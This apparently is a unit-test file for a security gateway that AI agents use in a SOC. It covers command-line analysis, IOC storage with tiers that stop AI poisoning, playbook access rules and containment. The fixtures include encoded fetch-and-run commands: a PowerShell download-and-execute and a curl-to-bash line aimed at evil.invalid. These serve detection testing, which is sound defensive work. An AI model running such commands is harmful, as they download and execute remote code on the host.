import base64
import unittest
from unittest.mock import AsyncMock, MagicMock, patch

from fastapi.testclient import TestClient

import app as gw
from cmd_analyzer import analyze_commandline


class ToolGatewayTests(unittest.TestCase):
    def setUp(self):
        self.client = TestClient(gw.app)
        gw.CASE_CALL_COUNTS.clear()
        gw.AUDIT_LOG.clear()
        gw.VT_CACHE.clear()

    def test_cmd_analyzer_decodes_utf16le_base64_and_extracts_iocs(self):
        script = "IEX (New-Object Net.WebClient).DownloadString('https://evil.invalid/payload.ps1')"
        encoded = base64.b64encode(script.encode("utf-16le")).decode("ascii")
        result = analyze_commandline(
            command_line=f"powershell.exe -NoP -W Hidden -Enc {encoded}",
            process_name=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_process=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        )
        self.assertEqual(result["severity"], "HIGH")
        self.assertGreaterEqual(result["risk_score"], 80)
        self.assertEqual(result["commands_executed"], [])
        self.assertIn("IEX", result["decoded_strings"][0]["decoded"])
        self.assertIn("https://evil.invalid/payload.ps1", result["extracted_iocs"]["urls"])
        self.assertIn("evil.invalid", result["extracted_iocs"]["domains"])
        self.assertIn("powershell.exe", result["lolbins"])

    def test_tool_catalog_contains_only_read_tools(self):
        res = self.client.get("/tools")
        self.assertEqual(res.status_code, 200)
        tools = res.json()["tools"]
        self.assertTrue(all(t["lane"] in {"read", "intel_write"} for t in tools))
        names = {t["name"] for t in tools}
        self.assertIn("cmd.analyze_commandline", names)
        self.assertIn("siem.get_process_tree", names)
        self.assertIn("siem.get_process_prevalence", names)
        self.assertNotIn("writeback.splunk.tune", names)

    def test_unknown_tool_is_rejected_with_403(self):
        res = self.client.post("/tools/siem.run_raw_spl/invoke", json={"case_id": "C-1", "arguments": {}})
        self.assertEqual(res.status_code, 403)

    def test_dual_lane_auth_and_quota(self):
        with patch.object(gw, "TOOL_GATEWAY_READ_TOKEN", "read-secret"), \
             patch.object(gw, "TOOL_GATEWAY_WRITE_TOKEN", "write-secret"), \
             patch.object(gw, "MAX_TOOL_CALLS_PER_CASE", 2):
            self.assertEqual(self.client.get("/tools").status_code, 401)
            self.assertEqual(self.client.get("/tools", headers={"Authorization": "Bearer write-secret"}).status_code, 401)
            self.assertEqual(self.client.get("/tools", headers={"Authorization": "Bearer read-secret"}).status_code, 200)

            # Read token cannot invoke writeback
            wb = self.client.post(
                "/writeback/splunk/tune",
                headers={"Authorization": "Bearer read-secret"},
                json={"rule_name": "R", "decision": "approved_all"},
            )
            self.assertEqual(wb.status_code, 401)

            # Per-case quota
            h = {"Authorization": "Bearer read-secret"}
            r1 = self.client.post("/tools/cmd.analyze_commandline/invoke", headers=h, json={"case_id": "C-Q", "arguments": {"command_line": "whoami"}})
            r2 = self.client.post("/tools/cmd.analyze_commandline/invoke", headers=h, json={"case_id": "C-Q", "arguments": {"command_line": "whoami"}})
            r3 = self.client.post("/tools/cmd.analyze_commandline/invoke", headers=h, json={"case_id": "C-Q", "arguments": {"command_line": "whoami"}})
            self.assertEqual(r1.status_code, 200)
            self.assertEqual(r2.status_code, 200)
            self.assertEqual(r3.status_code, 429)

    def test_gateway_console_and_overview(self):
        html = self.client.get("/")
        self.assertEqual(html.status_code, 200)
        self.assertIn("Tool Vault Gateway", html.text)
        self.assertIn('id="tab-siem"', html.text)
        self.assertIn('id="tab-phish"', html.text)
        self.assertIn('id="tab-cmd"', html.text)
        self.assertIn('id="tab-vt"', html.text)
        self.assertIn('id="tab-ioc"', html.text)
        self.assertIn('id="tab-twin"', html.text)
        self.assertIn('id="iocAuditBody"', html.text)
        self.assertIn('id="twinAuditBody"', html.text)
        ov = self.client.get("/api/overview")
        self.assertEqual(ov.status_code, 200)
        self.assertEqual(len(ov.json()["tools"]), 26)

    def test_playbook_policy_enforcement(self):
        with patch.object(gw, "ENFORCE_PLAYBOOK_POLICY", True):
            missing = self.client.post("/tools/cmd.analyze_commandline/invoke", json={"case_id": "C-1", "arguments": {"command_line": "whoami"}})
            self.assertEqual(missing.status_code, 403)
            self.assertEqual(gw.AUDIT_LOG[0]["status"], "denied_policy")

            cross_pb2 = self.client.post("/tools/phish.analyze_payload/invoke", json={"case_id": "C-2", "playbook_id": "PB-002", "arguments": {}})
            self.assertEqual(cross_pb2.status_code, 403)
            self.assertEqual(gw.AUDIT_LOG[0]["status"], "denied_policy")

            cross_pb1 = self.client.post("/tools/cmd.analyze_commandline/invoke", json={"case_id": "C-3", "playbook_id": "PB-001", "arguments": {"command_line": "whoami"}})
            self.assertEqual(cross_pb1.status_code, 403)

            allowed_pb2 = self.client.post("/tools/cmd.analyze_commandline/invoke", json={"case_id": "C-4", "playbook_id": "PB-002", "arguments": {"command_line": "whoami"}})
            self.assertEqual(allowed_pb2.status_code, 200)

            operator = self.client.post("/tools/cmd.analyze_commandline/invoke", json={"case_id": "gateway-ui", "playbook_id": "OPERATOR", "arguments": {"command_line": "whoami"}})
            self.assertEqual(operator.status_code, 200)

    def test_vt_lookup_skips_non_routable_and_caches_result(self):
        fake_resp = MagicMock()
        fake_resp.status_code = 200
        fake_resp.raise_for_status = MagicMock()
        fake_resp.json.return_value = {
            "data": {
                "attributes": {
                    "last_analysis_stats": {"malicious": 0, "suspicious": 0, "harmless": 70, "undetected": 20},
                    "reputation": 100,
                    "as_owner": "GOOGLE",
                    "country": "US",
                }
            }
        }
        with patch.object(gw, "VT_API_KEY", "test-vt-key"), \
             patch("httpx.AsyncClient.get", new_callable=AsyncMock, return_value=fake_resp) as mock_get:
            r_priv = self.client.post("/tools/vt.lookup_ioc/invoke", json={"case_id": "C-VT", "playbook_id": "PB-002", "arguments": {"ioc": "127.0.0.1"}})
            r_inv = self.client.post("/tools/vt.lookup_ioc/invoke", json={"case_id": "C-VT", "playbook_id": "PB-002", "arguments": {"ioc": "bad.invalid"}})
            self.assertEqual(r_priv.status_code, 200)
            self.assertEqual(r_priv.json()["status"], "skipped_non_routable")
            self.assertEqual(r_inv.status_code, 200)
            self.assertEqual(r_inv.json()["status"], "skipped_non_routable")
            mock_get.assert_not_awaited()

            r_first = self.client.post("/tools/vt.lookup_ioc/invoke", json={"case_id": "C-VT", "playbook_id": "PB-002", "arguments": {"ioc": "8.8.8.8"}})
            r_second = self.client.post("/tools/vt.lookup_ioc/invoke", json={"case_id": "C-VT", "playbook_id": "PB-002", "arguments": {"ioc": "8.8.8.8"}})
            self.assertEqual(r_first.status_code, 200)
            self.assertEqual(r_first.json()["result"]["verdict"], "CLEAN")
            self.assertFalse(r_first.json()["result"]["cached"])
            self.assertEqual(r_second.status_code, 200)
            self.assertEqual(r_second.json()["result"]["verdict"], "CLEAN")
            self.assertTrue(r_second.json()["result"]["cached"])
            mock_get.assert_awaited_once()

    def test_custom_ioc_store_lookup_expiry_and_rest_api(self):
        import sqlite3
        from pathlib import Path
        from tempfile import TemporaryDirectory

        with TemporaryDirectory() as tmpdir, \
             patch.object(gw, "IOC_DB_PATH", Path(tmpdir) / "iocs.db"):
            # AI stores suspicious email via PB-001
            st = self.client.post("/tools/ioc.store/invoke", json={
                "case_id": "CASE-1", "playbook_id": "PB-001",
                "arguments": {"ioc": "phish@bad.invalid", "verdict": "SUSPICIOUS", "description": "Credential lure", "ttl_days": 30},
            })
            self.assertEqual(st.status_code, 200)
            self.assertEqual(st.json()["result"]["action"], "created")
            self.assertEqual(st.json()["result"]["ioc_type"], "email")

            # Lookup hits and increments hit_count
            lk = self.client.post("/tools/ioc.lookup/invoke", json={
                "case_id": "CASE-2", "playbook_id": "PB-001",
                "arguments": {"ioc": "phish@bad.invalid"},
            })
            self.assertTrue(lk.json()["result"]["found"])
            self.assertEqual(lk.json()["result"]["record"]["hit_count"], 1)

            # Private IP is skipped
            priv = self.client.post("/tools/ioc.store/invoke", json={
                "case_id": "CASE-1", "playbook_id": "PB-002",
                "arguments": {"ioc": "127.0.0.1", "description": "Loopback test"},
            })
            self.assertEqual(priv.json()["result"]["status"], "skipped_private_ip")

            # Expired IOC returns found=False, expired_match=True
            conn = sqlite3.connect(str(Path(tmpdir) / "iocs.db"))
            conn.execute("UPDATE custom_iocs SET expires_at='2020-01-01T00:00:00+00:00' WHERE ioc='phish@bad.invalid'")
            conn.commit()
            conn.close()
            exp = self.client.post("/tools/ioc.lookup/invoke", json={
                "case_id": "CASE-3", "playbook_id": "PB-001",
                "arguments": {"ioc": "phish@bad.invalid"},
            })
            self.assertFalse(exp.json()["result"]["found"])
            self.assertTrue(exp.json()["result"]["expired_match"])

            # Analyst REST API create -> list -> delete
            created = self.client.post("/api/iocs", json={
                "ioc": "drop.invalid", "verdict": "MALICIOUS", "description": "C2 staging domain", "ttl_days": 60,
            })
            self.assertEqual(created.status_code, 200)
            ioc_id = created.json()["record"]["id"]
            listed = self.client.get("/api/iocs").json()
            self.assertEqual(listed["total"], 1)
            self.assertEqual(listed["stats"]["expired"], 1)
            deleted = self.client.delete(f"/api/iocs/{ioc_id}")
            self.assertEqual(deleted.status_code, 200)
            self.assertEqual(self.client.get("/api/iocs").json()["total"], 0)

    def test_pb004_linux_pbac_and_base64_decode(self):
        # PB-004 allows cmd.analyze_commandline and decodes Unix UTF-8 base64 -d
        r = self.client.post("/tools/cmd.analyze_commandline/invoke", json={
            "case_id": "CASE-LNX-1",
            "playbook_id": "PB-004",
            "arguments": {
                "process_name": "/usr/bin/bash",
                "parent_process": "/usr/sbin/nginx",
                "command_line": "bash -c 'echo Y3VybCBodHRwOi8vZXZpbC5pbnZhbGlkL3NoZWxsLnNoIHwgYmFzaA== | base64 -d | bash'",
            },
        })
        self.assertEqual(r.status_code, 200)
        res = r.json()["result"]
        self.assertEqual(res["severity"], "HIGH")
        self.assertTrue(any("evil.invalid/shell.sh" in d["decoded"] for d in res["decoded_strings"]))
        self.assertIn("evil.invalid", res["extracted_iocs"]["domains"])
        # PB-004 MUST block email/phishing tools
        for forbidden in ("phish.analyze_payload", "siem.correlate_user_email"):
            deny = self.client.post(f"/tools/{forbidden}/invoke", json={
                "case_id": "CASE-LNX-1",
                "playbook_id": "PB-004",
                "arguments": {},
            })
            self.assertEqual(deny.status_code, 403)

    def test_n1_two_tier_ioc_and_n4_replay_cache(self):
        from pathlib import Path
        from tempfile import TemporaryDirectory

        with TemporaryDirectory() as tmpdir, \
             patch.object(gw, "IOC_DB_PATH", Path(tmpdir) / "iocs.db"), \
             patch.object(gw, "REPLAY_CACHE_PATH", Path(tmpdir) / "replay.db"):
            # 1. AI cannot poison known-good allowlisted IOC
            kg = self.client.post("/tools/ioc.store/invoke", json={
                "case_id": "C1", "playbook_id": "PB-002",
                "arguments": {"ioc": "8.8.8.8", "verdict": "MALICIOUS", "description": "Poison attempt"},
            }).json()["result"]
            self.assertEqual(kg["status"], "blocked_allowlisted")

            # 2. AI stores normal IOC as PROVISIONAL (not VERIFIED)
            st = self.client.post("/tools/ioc.store/invoke", json={
                "case_id": "C1", "playbook_id": "PB-002",
                "arguments": {"ioc": "c2.bad.invalid", "verdict": "MALICIOUS", "description": "Suspected C2"},
            }).json()["result"]
            self.assertEqual(st["trust_tier"], "PROVISIONAL")
            ioc_id = st["record"]["id"]

            # 3. Analyst promotes to VERIFIED
            ver = self.client.post(f"/api/iocs/{ioc_id}/verify", json={"reviewer": "Alice"})
            self.assertEqual(ver.status_code, 200)
            self.assertEqual(ver.json()["record"]["trust_tier"], "VERIFIED")

            # 4. AI cannot overwrite/downgrade a VERIFIED entry
            ov = self.client.post("/tools/ioc.store/invoke", json={
                "case_id": "C2", "playbook_id": "PB-002",
                "arguments": {"ioc": "c2.bad.invalid", "verdict": "BENIGN", "description": "Downgrade attempt"},
            }).json()["result"]
            self.assertEqual(ov["action"], "corroborated_verified")
            self.assertEqual(ov["verdict"], "MALICIOUS")
            self.assertEqual(ov["trust_tier"], "VERIFIED")

            # 5. N4 replay cache record -> replay
            with patch.object(gw, "REPLAY_CACHE_MODE", "record"):
                gw._replay_put("vt.lookup_ioc", {"ioc": "x.invalid"}, {"status": "ok", "verdict": "CLEAN"})
            with patch.object(gw, "REPLAY_CACHE_MODE", "replay"):
                self.assertEqual(gw._replay_get("vt.lookup_ioc", {"ioc": "x.invalid"})["verdict"], "CLEAN")

    def test_m45_digital_twin_pbac_and_containment(self):
        from pathlib import Path
        from tempfile import TemporaryDirectory
        from digital_twin import DigitalTwinStore

        with TemporaryDirectory() as tmpdir, \
             patch.object(gw, "DIGITAL_TWIN", DigitalTwinStore(Path(tmpdir) / "twin.db")), \
             patch.object(gw, "ENFORCE_PLAYBOOK_POLICY", True):
            # 1. ITSM ticket verification: real seeded ticket vs spoofed ticket
            real_t = self.client.post("/tools/itsm.lookup_ticket/invoke", json={
                "case_id": "C-DT-1", "playbook_id": "PB-002",
                "agent_name": "ITSM Twin Agent (PB-002)", "model_used": "nvidia/nemotron-3.5-lightning:free",
                "arguments": {"ticket_id": "INC0048291"},
            })
            self.assertEqual(real_t.status_code, 200)
            self.assertTrue(real_t.json()["result"]["verified"])
            self.assertEqual(gw.AUDIT_LOG[0]["agent_name"], "ITSM Twin Agent (PB-002)")
            self.assertEqual(gw.AUDIT_LOG[0]["model_used"], "nvidia/nemotron-3.5-lightning:free")
            self.assertEqual(gw.AUDIT_LOG[0]["category"], "ITSM (Twin)")

            fake_t = self.client.post("/tools/itsm.lookup_ticket/invoke", json={
                "case_id": "C-DT-1", "playbook_id": "PB-002", "arguments": {"ticket_id": "INC9999999"},
            })
            self.assertEqual(fake_t.status_code, 200)
            self.assertFalse(fake_t.json()["result"]["verified"])

            # 2. CMDB lookup returns seeded prod asset
            asset = self.client.post("/tools/cmdb.get_asset_context/invoke", json={
                "case_id": "C-DT-1", "playbook_id": "PB-002", "arguments": {"host": "win-srv-04"},
            })
            self.assertEqual(asset.status_code, 200)
            self.assertTrue(asset.json()["result"]["found"])
            self.assertEqual(asset.json()["result"]["criticality"], "tier1_prod")

            # 3. mail.search_similar_campaign blocked under PB-002
            blocked = self.client.post("/tools/mail.search_similar_campaign/invoke", json={
                "case_id": "C-DT-1", "playbook_id": "PB-002", "arguments": {"sender_domain": "evil.invalid"},
            })
            self.assertEqual(blocked.status_code, 403)

            # 4. Signed allowlist check
            sig = self.client.post("/tools/ti.check_signed_allowlist/invoke", json={
                "case_id": "C-DT-1", "playbook_id": "PB-002",
                "arguments": {"image_path": r"C:\Windows\System32\svchost.exe", "signature": "Microsoft Windows", "signed": True},
            })
            self.assertEqual(sig.status_code, 200)
            self.assertTrue(sig.json()["result"]["allowlisted"])

            # 5. Stateful containment write-lane: contain -> stats/CMDB show ACTIVE -> release -> RELEASED
            c_res = self.client.post("/writeback/contain", json={
                "target_type": "host", "target_val": "win-srv-04", "action": "ISOLATED",
                "reason": "LSASS dump", "case_id": "C-DT-1", "actor": "Alice",
            })
            self.assertEqual(c_res.status_code, 200)
            self.assertEqual(c_res.json()["record"]["action"], "ISOLATED")
            self.assertEqual(c_res.json()["record"]["status"], "ACTIVE")

            stats = self.client.get("/api/twin/stats").json()["stats"]
            self.assertEqual(stats["active_containments"], 1)

            r_res = self.client.post("/writeback/release", json={
                "target_type": "host", "target_val": "win-srv-04", "actor": "Alice",
            })
            self.assertEqual(r_res.status_code, 200)
            self.assertEqual(r_res.json()["record"]["status"], "RELEASED")


if __name__ == "__main__":
    unittest.main()
